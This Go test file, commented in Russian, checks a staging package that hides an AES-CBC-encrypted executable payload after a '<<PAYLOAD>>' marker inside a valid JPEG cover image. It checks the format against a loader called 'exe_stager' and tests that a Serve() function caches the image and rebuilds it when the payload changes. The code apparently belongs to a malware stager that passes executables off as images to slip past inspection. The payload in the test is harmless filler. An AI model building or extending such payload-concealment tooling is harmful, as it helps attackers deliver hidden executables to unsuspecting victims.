package stage

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"
)

// Тест повторяет логику exe_stager: находит маркер <<PAYLOAD>>, вычитывает
// base64, декодирует JSON {key,iv,blob} и расшифровывает AES-CBC блоб.
func TestBuildFormatMatchesLoader(t *testing.T) {
	dir := t.TempDir()
	if err := Init(dir); err != nil {
		t.Fatal(err)
	}

	payload := bytes.Repeat([]byte("MZpayload-test-"), 64) // 1 КБ, не кратен 16
	if err := os.WriteFile(PayloadPath(), payload, 0o644); err != nil {
		t.Fatal(err)
	}

	img, err := Build()
	if err != nil {
		t.Fatalf("build: %v", err)
	}

	// 1. маркер
	markerPos := bytes.Index(img, []byte(Marker))
	if markerPos < 0 {
		t.Fatal("marker <<PAYLOAD>> not found")
	}

	// 2. base64-JSON после маркера
	b64 := img[markerPos+len(Marker):]
	// лоадер читает base64 до первого не-base64 символа
	end := 0
	for end < len(b64) {
		c := b64[end]
		ok := (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
			(c >= '0' && c <= '9') || c == '+' || c == '/' || c == '='
		if !ok {
			break
		}
		end++
	}
	jsonBytes, err := base64.StdEncoding.DecodeString(string(b64[:end]))
	if err != nil {
		t.Fatalf("decode b64 json: %v", err)
	}

	var payloadMap map[string]string
	if err := json.Unmarshal(jsonBytes, &payloadMap); err != nil {
		t.Fatalf("unmarshal json: %v", err)
	}

	key, err1 := base64.StdEncoding.DecodeString(payloadMap["key"])
	iv, err2 := base64.StdEncoding.DecodeString(payloadMap["iv"])
	blob, err3 := base64.StdEncoding.DecodeString(payloadMap["blob"])
	if err1 != nil || err2 != nil || err3 != nil {
		t.Fatalf("decode fields: %v %v %v", err1, err2, err3)
	}
	if len(key) != 32 || len(iv) != 16 {
		t.Fatalf("bad key/iv sizes: key=%d iv=%d", len(key), len(iv))
	}

	// 3. AES-CBC расшифровка (как aesCbcDecrypt в лоадере)
	block, _ := aes.NewCipher(key)
	if len(blob)%aes.BlockSize != 0 {
		t.Fatalf("blob not block-aligned: %d", len(blob))
	}
	plain := make([]byte, len(blob))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(plain, blob)

	// PKCS7 unpad
	pad := int(plain[len(plain)-1])
	if pad < 1 || pad > 16 || pad > len(plain) {
		t.Fatalf("bad padding: %d", pad)
	}
	plain = plain[:len(plain)-pad]

	if !bytes.Equal(plain, payload) {
		t.Fatalf("roundtrip mismatch: got %d bytes, want %d", len(plain), len(payload))
	}

	// 4. cover должен быть валидным JPEG (начинается с FF D8 FF)
	if !bytes.HasPrefix(img[:markerPos], []byte{0xFF, 0xD8, 0xFF}) {
		t.Fatal("cover is not a JPEG")
	}

	// 5. output-файл записан
	if _, err := os.Stat(filepath.Join(dir, "test.jpg")); err != nil {
		t.Fatalf("output image not written: %v", err)
	}

	// 6. Serve() отдаёт из кэша без пересборки
	img2, err := Serve()
	if err != nil {
		t.Fatalf("serve: %v", err)
	}
	if !bytes.Equal(img, img2) {
		t.Fatal("Serve returned different image")
	}

	// 7. изменение payload -> пересборка
	payload2 := append([]byte{}, payload...)
	payload2[0] = 'X'
	if err := os.WriteFile(PayloadPath(), payload2, 0o644); err != nil {
		t.Fatal(err)
	}
	img3, err := Serve()
	if err != nil {
		t.Fatalf("serve rebuild: %v", err)
	}
	if bytes.Equal(img3, img) {
		t.Fatal("image was not rebuilt after payload change")
	}
}
